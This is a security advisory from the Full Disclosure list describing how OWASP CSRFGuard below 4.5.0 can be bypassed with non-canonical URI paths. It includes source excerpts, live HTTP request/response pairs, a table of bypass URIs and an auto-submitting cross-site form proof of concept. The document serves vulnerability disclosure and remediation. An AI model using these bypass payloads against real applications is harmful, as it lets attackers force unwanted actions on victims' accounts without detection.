---
title: OWASP CSRFGuard <4.5.0 Cross-Site Request Forgery (CSRF) Protection Bypass via Non-Canonical Request Uniform Resource Identifier (URI) Paths
source: https://seclists.org/fulldisclosure/2026/Dec/50
source_host: seclists.org
clip_date: 2026-12-22T15:30:09+08:00
trace_id: 82e25c34-c26d-4357-a099-4a7a10234f7c
content_hash: c3fbab0a307d974aafa19978eca1a9d2932026b3e08f2528d83643a3e7a30cba
status: synced
tags: []
series: null
feed_source: Full Disclosure·漏洞披露
ai_summary: null
ai_summary_style: null
images_status:
  total: 0
  succeeded: 0
  failed_urls: []
notion_page_id: 43e75244-d011-8109-bbf9-e9469ad6654d
ioc: null
---

## Full Disclosure mailing list archives

## OWASP CSRFGuard <4.5.0 Cross-Site Request Forgery (CSRF) Protection Bypass via Non-Canonical Request Uniform Resource Identifier (URI) Paths

* * *

*From*: Daniel Owens via Fulldisclosure <fulldisclosure () seclists org>  
*Date*: Thu, 17 Dec 2026 18:41:29 +0000  

* * *

````swift
CSRFGuard versions 4.5.0 and below (as well as the current snapshot) allow bypassing cross-site request forgery (CSRF) 
protections if `org.owasp.csrfguard.Protect` is set to `true` or if any `org.owasp.csrfguard.unprotected.*` flags are 
set with any kind of wildcard (examples below) by using non-canonical request Uniform Resource Identifier (URI) paths 
-- paths with `;x` or `..`, for example.

Impact
An attacker can craft a request that leverages a non-canonical request to bypass the protected entries list or 
inappropriately match the unprotected list, causing the OWASP CSRFGuard to completely ignore the request.  By simply 
decorating the target path with a trailing path parameter such as `;x.html`, a parameterised dot segment such as `..;`, 
or a percent-encoded character, CSRFGuard misclassifies the decorated path -- since it does not normalise and 
canonicalise the path.  If the misclassification is that the action is unprotected, the CSRF protections are completely 
removed; if the misclassification is that the action is protected, they will be enforced incorrectly (causing denial of 
service conditions, etc., since it will be incorrectly blocking legitimate requests that lack the nonce).  An 
"unprotected" classification means that none of the configured actions (e.g., `Log`, `Redirect`, and `Invalidate`) will 
fire and the forged request leaves no CSRFGuard audit record, stripping operators of the signal the library advertises.

Examples
The Code
There are two pathways, causing separate issues and different methods of exploitation, but resulting in the same thing 
-- the CSRFGuard ignoring the request and allowing it through.  The first is caused by the unprotected regular 
expressions being loose (as well as how it uses them) -- to include the samples in the configuration file -- and the 
second that entering "protected" mode causes the system to leverage the explicit `org.owasp.csrfguard.protected` list 
(making everything not therein unprotected), although proper normalisation and canonicalisation prior to performing the 
checks would greatly reduce the working payloads without even needing to do much else (the regular expression 
functionality and examples must be tightened, though, to fully close the gap).

`CsrfGuardFilter` calls to `CsrfValidator.isValid(HttpServletRequest,HttpServletResponse)` on every request, which 
obtains a `ProtectionResult`.  The filter evaluates `getRequestURI()`, which returns the raw path from the request line 
-- neither percent-decoded nor stripped of path parameters -- whilst the container (e.g., Tomcat) selects the target 
servlet using the decoded and normalised path.  When the result is classified as unprotected the method returns `true` 
and token checks do not run.  The only transformation applied to the request URI, and to every configured page value, 
is `CsrfGuardUtils.normalizeResourceURI(String)`.  Despite the method's name, it merely prepends a leading `/` when one 
is missing -- it does not percent-decode, remove `;` path parameters, resolve `.` or `..` segments, or collapse 
repeated slashes.  Configured protected and unprotected pages receive the same trivial treatment through 
`PropertiesConfigurationProvider.getPageProperty(Properties,String,String)`, and wildcard, extension, and 
regular-expression rules are not normalised at all.

Every matching primitive compares the configured rule with the raw string, leveraging `String.equals`, a 
`regionMatches` prefix test, a last-slash and last-period extension test, or a full regular-expression match.  A 
`;x.html` suffix, as such, satisfies `isExtensionMatch` for a `*.html` rule, a `..;` segment after an excluded prefix 
satisfies `isUriPathMatch` (the character after the prefix is `/`), and an exact-match protected page fails `equals` as 
soon as any character is percent-encoded or a path parameter is appended thereto.  Whenever no rule matches, 
`isUriMatch` returns the mode's default, which is "unprotected" under `Protect=true`.

```java
    public boolean isValid(final HttpServletRequest request, final HttpServletResponse response) {
        final boolean isValid;

        final ILogger logger = this.csrfGuard.getLogger();
        final String normalizedResourceURI = CsrfGuardUtils.normalizeResourceURI(request);
        final ProtectionResult protectionResult = isProtectedPageAndMethod(request);
        if (protectionResult.isProtected()) {
            logger.log(LogLevel.Debug, String.format("CSRFGuard analyzing protected resource: '%s'", 
normalizedResourceURI));
            isValid = isTokenValidInRequest(request, response, protectionResult.getResourceIdentifier());
        } else {
            logger.log(LogLevel.Debug, String.format("Unprotected page: %s", normalizedResourceURI));
            isValid = true;
        }

        return isValid;
    }
```
Code snippet from `org.owasp.csrfguard.CsrfValidator`, 
`csrfguard/src/main/java/org/owasp/csrfguard/CsrfValidator.java`, lines 60-75, showing an unprotected classification 
returning `true` without any token check

```java
    private ProtectionResult isProtectedPageAndMethod(final HttpServletRequest request) {
        return isProtectedPageAndMethod(request.getRequestURI(), request.getMethod());
    }
```
Code snippet from `org.owasp.csrfguard.CsrfValidator`, 
`csrfguard/src/main/java/org/owasp/csrfguard/CsrfValidator.java`, lines 144-146, showing the raw `getRequestURI()` 
value being used as the basis of the protection decision

```java
    public static String normalizeResourceURI(final HttpServletRequest httpServletRequest) {
        return normalizeResourceURI(httpServletRequest.getRequestURI());
    }

    public static String normalizeResourceURI(final String resourceURI) {
        return resourceURI.startsWith("/") ? resourceURI : '/' + resourceURI;
    }
```
Code snippet from `org.owasp.csrfguard.util.CsrfGuardUtils`, 
`csrfguard/src/main/java/org/owasp/csrfguard/util/CsrfGuardUtils.java`, lines 132-138, showing that "normalisation" 
merely prepends a leading slash

```java
                private String getPageProperty(final Properties properties, final String propertyKey, final String 
propertyKeyPrefix) {
                                String result = null;
                                final String pageProperty = getPrimaryPropertyDirective(propertyKey, propertyKeyPrefix);

                                if (Objects.nonNull(pageProperty)) {
                                                final String pageUri = PropertyUtils.getProperty(properties, 
propertyKey);

                                                result = isSpecialUriDescriptor(pageUri) ? pageUri
                                                                                                                        
                                                                                        : 
CsrfGuardUtils.normalizeResourceURI(pageUri);
                                }

                                return result;
                }
```
Code snippet from `org.owasp.csrfguard.config.PropertiesConfigurationProvider`, 
`csrfguard/src/main/java/org/owasp/csrfguard/config/PropertiesConfigurationProvider.java`, lines 511-523, showing 
configured page values receiving the same leading-slash treatment

```java
    private static boolean isUriPathMatch(final String configuredPageUri, final String requestUri) {
        return configuredPageUri.equals("/*") || (configuredPageUri.endsWith("/*") && 
(configuredPageUri.regionMatches(0, requestUri, 0, configuredPageUri.length() - 2)
                                                                                   && ((requestUri.length() == 
(configuredPageUri.length() - 2)) || ('/' == requestUri.charAt(configuredPageUri.length() - 2)))));
    }

    private static boolean isExtensionMatch(final String testPath, final String requestPath) {
        final boolean result;
        if (StringUtils.startsWith(testPath, "*.")) {
            final int slash = requestPath.lastIndexOf('/');
            final int period = requestPath.lastIndexOf('.');

            if ((slash >= 0)
                && (period > slash)
                && (period != requestPath.length() - 1)
                && ((requestPath.length() - period) == (testPath.length() - 1))) {
                result = testPath.regionMatches(2, requestPath, period + 1, testPath.length() - 2);
            } else {
                result = false;
            }
        } else {
            result = false;
        }

        return result;
    }
```
Code snippet from `org.owasp.csrfguard.CsrfValidator`, 
`csrfguard/src/main/java/org/owasp/csrfguard/CsrfValidator.java`, lines 101-128, showing prefix and extension matching 
applied to the raw request URI

```java
    private ProtectionResult isUriMatch(final String configuredPageUri, final String requestUri) {
        if (Objects.nonNull(configuredPageUri)) {
            if (configuredPageUri.equals(requestUri) || isUriPathMatch(configuredPageUri, requestUri) || 
isExtensionMatch(configuredPageUri, requestUri)) {
                return new ProtectionResult(true, requestUri);
            } else if (isUriRegexMatch(configuredPageUri, requestUri)) {
                return new ProtectionResult(true, configuredPageUri);
            } else {
                return new ProtectionResult(false, requestUri);
            }
        } else {
            return new ProtectionResult(false, requestUri);
        }
    }

    private boolean isUriRegexMatch(final String configuredPageUri, final String requestUri) {
        return RegexValidationUtil.isTestPathRegex(configuredPageUri) && 
this.csrfGuard.getRegexPatternCache().computeIfAbsent(configuredPageUri, k -> Pattern.compile(configuredPageUri))
                                                                                       .matcher(requestUri)
                                                                                       .matches();
    }
```
Code snippet from `org.owasp.csrfguard.CsrfValidator`, 
`csrfguard/src/main/java/org/owasp/csrfguard/CsrfValidator.java`, lines 175-193, showing exact and regular-expression 
matching applied to the raw request URI

```java
    private void handleSession(final HttpServletRequest httpServletRequest, final InterceptRedirectResponse 
interceptRedirectResponse, final FilterChain filterChain,
                               final LogicalSession logicalSession, final CsrfGuard csrfGuard) throws IOException, 
ServletException {

        final String logicalSessionKey = logicalSession.getKey();

        if (logicalSession.isNew() && csrfGuard.isUseNewTokenLandingPage()) {
            csrfGuard.writeLandingPage(httpServletRequest, interceptRedirectResponse, logicalSessionKey);
        } else if (new CsrfValidator().isValid(httpServletRequest, interceptRedirectResponse)) {
            filterChain.doFilter(httpServletRequest, interceptRedirectResponse);
        } else {
            logInvalidRequest(httpServletRequest, csrfGuard);
        }

        // TODO this is not needed in case of un-protected pages
        final String requestURI = httpServletRequest.getRequestURI();
        final String generatedToken = csrfGuard.getTokenService().generateTokensIfAbsent(logicalSessionKey, 
httpServletRequest.getMethod(), requestURI);

        CsrfGuardUtils.addResponseTokenHeader(csrfGuard, httpServletRequest, interceptRedirectResponse, new 
TokenTO(Collections.singletonMap(requestURI, generatedToken)));
    }
```
Code snippet from `org.owasp.csrfguard.CsrfGuardFilter`, 
`csrfguard/src/main/java/org/owasp/csrfguard/CsrfGuardFilter.java`, lines 88-106, showing an unprotected request 
forwarded to the application servlet and the raw request URI reused verbatim as the token key

Documented Unprotected-Page Rule Forms
The default configuration file shipped with the library includes sample extension, path-prefix, and regular-expression 
exclusions configurations, any one of which will, if enabled under the default protection mode, result in the bypass 
vulnerability (even with `org.owasp.csrfguard.Protect` set to its defaults or explicitly set to `false`).  This is, of 
course, in addition to merely having `org.owasp.csrfguard.Protect` set to `true` allowing the bypasses.

```properties
# org.owasp.csrfguard.unprotected.Tag = %servletContext%/tag.jsp
# org.owasp.csrfguard.unprotected.JavaScriptServlet = %servletContext%/JavaScriptServlet
# org.owasp.csrfguard.unprotected.Html = *.html
# org.owasp.csrfguard.unprotected.Public = %servletContext%/Public/*
#
# Regex example starts with ^ and ends with $, and the %servletContext% is evaluated before the regex:
# org.owasp.csrfguard.unprotected.PublicServlet = ^%servletContext%/.*Public\.do$
```
Code snippet from `csrfguard`'s `csrfguard/src/main/resources/csrfguard.properties`, lines 228-234, showing the 
documented exclusion rule forms that are exploitable

Sample Request and Response Pairs on Apache Tomcat 8.5.100
The sequence below demonstrates the issue against `csrfguard-test-jsp` deployed on Apache Tomcat 8.5.100 bound to 
`127.0.0.1:8080`.  A single line -- `org.owasp.csrfguard.unprotected.Html=*.html`, copied verbatim from the library's 
own shipped documented example -- was temporarily added to the live overlay to exercise the extension-match code path 
and reverted immediately after the test.

Control Following Addition of the `*.html` Rule
After the documented `org.owasp.csrfguard.unprotected.Html=*.html` line is appended to the live overlay and Apache 
Tomcat is restarted, the undecorated path is still rejected.  This control rules out the possibility that the new rule 
accidentally unprotected the canonical path.

```http
POST /HelloServlet HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: curl/8.21.0
Accept: */*
```
The attacker repeats the undecorated token-less POST after the `*.html` rule has been loaded

```http
HTTP/1.1 302
Location: /error.html
Content-Length: 0
```
The server still redirects to the error page; the new rule leaves the canonical path protected

Exploit via Trailing Path Parameter
The attacker reissues the same request with a four-character `;x.html` suffix appended to the request line.  
`CsrfValidator.isExtensionMatch` sees the raw URI ending in `.html` and classifies the request as unprotected, whilst 
Apache Tomcat strips the `;x.html` path parameter during servlet mapping and routes the request to the real, unmodified 
`HelloServlet`.

```http
POST /HelloServlet;x.html HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: curl/8.21.0
Accept: */*
```
The attacker submits the same token-less POST with a `;x.html` path parameter appended

```http
HTTP/1.1 200
Content-Type: text/plain
Content-Length: 13

Hello World!
```
The real servlet body is returned with zero token validation and the container log carries no CSRFGuard rejection entry 
whatsoever, confirming the end-to-end bypass of the library's sole control under a configuration pattern taken directly 
from its own documentation

Sample Bypass Request Uniform Resource Identifiers (URI) Across Rule Forms
The table below enumerates concrete request URIs for each protection mode and rule form, using a context path of `/ctx` 
and a state-changing endpoint at `/ctx/deleteAccount`.  The CSRFGuard decision column was traced through the matching 
code snippets above and corroborated in the live `HelloServlet;x.html` capture; the dispatch column reflects Apache 
Tomcat's path-parameter removal, percent-decoding, and dot-segment resolution.  Web browsers send `;`, `..;`, and 
percent-encoded octets in a form's `action` path unchanged, so every URI listed below can be delivered by a cross-site 
Hypertext Markup Language (HTML) form.

```text
Mode                    Configured rule                                               Attacker request URI              
                      CSRFGuard decision                                                Container dispatches to
-------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------
Protect=true     protected   = /ctx/deleteAccount            /ctx/deleteAccount;x                                   
equals fails -> unprotected                      /ctx/deleteAccount
Protect=true     protected   = /ctx/deleteAccount            /ctx/%64eleteAccount                                equals 
fails -> unprotected                      /ctx/deleteAccount
Protect=true     protected   = /ctx/deleteAccount            /ctx/x/..;/deleteAccount                             
equals fails -> unprotected                      /ctx/deleteAccount
Default                unprotected = *.html                                    /ctx/deleteAccount;x.html                
        isExtensionMatch -> unprotected      /ctx/deleteAccount
Default                unprotected = /ctx/Public/*                      /ctx/Public/..;/deleteAccount                  
isUriPathMatch -> unprotected      /ctx/deleteAccount
Default                unprotected = ^/ctx/.*Public\.do$          /ctx/deleteAccount.do;Public.do           
isUriRegexMatch -> unprotected      /ctx/deleteAccount.do
```
Request URIs traced through `CsrfValidator`, showing CSRFGuard's classification alongside the resource Apache Tomcat 
actually dispatches to

```html
<html>
  <body onload="document.forms[0].submit()">
    <form method="POST" action="https://victim.example/ctx/deleteAccount;x.html";>
      <input type="hidden" name="confirm" value="true">
    </form>
  </body>
</html>
```
An attacker-hosted page silently submitting a token-less cross-site POST to a decorated URI, which CSRFGuard treats as 
unprotected under a `*.html` exclusion
_______________________________________________
Sent through the Full Disclosure mailing list
https://nmap.org/mailman/listinfo/fulldisclosure
Web Archives & RSS: https://seclists.org/fulldisclosure/
````
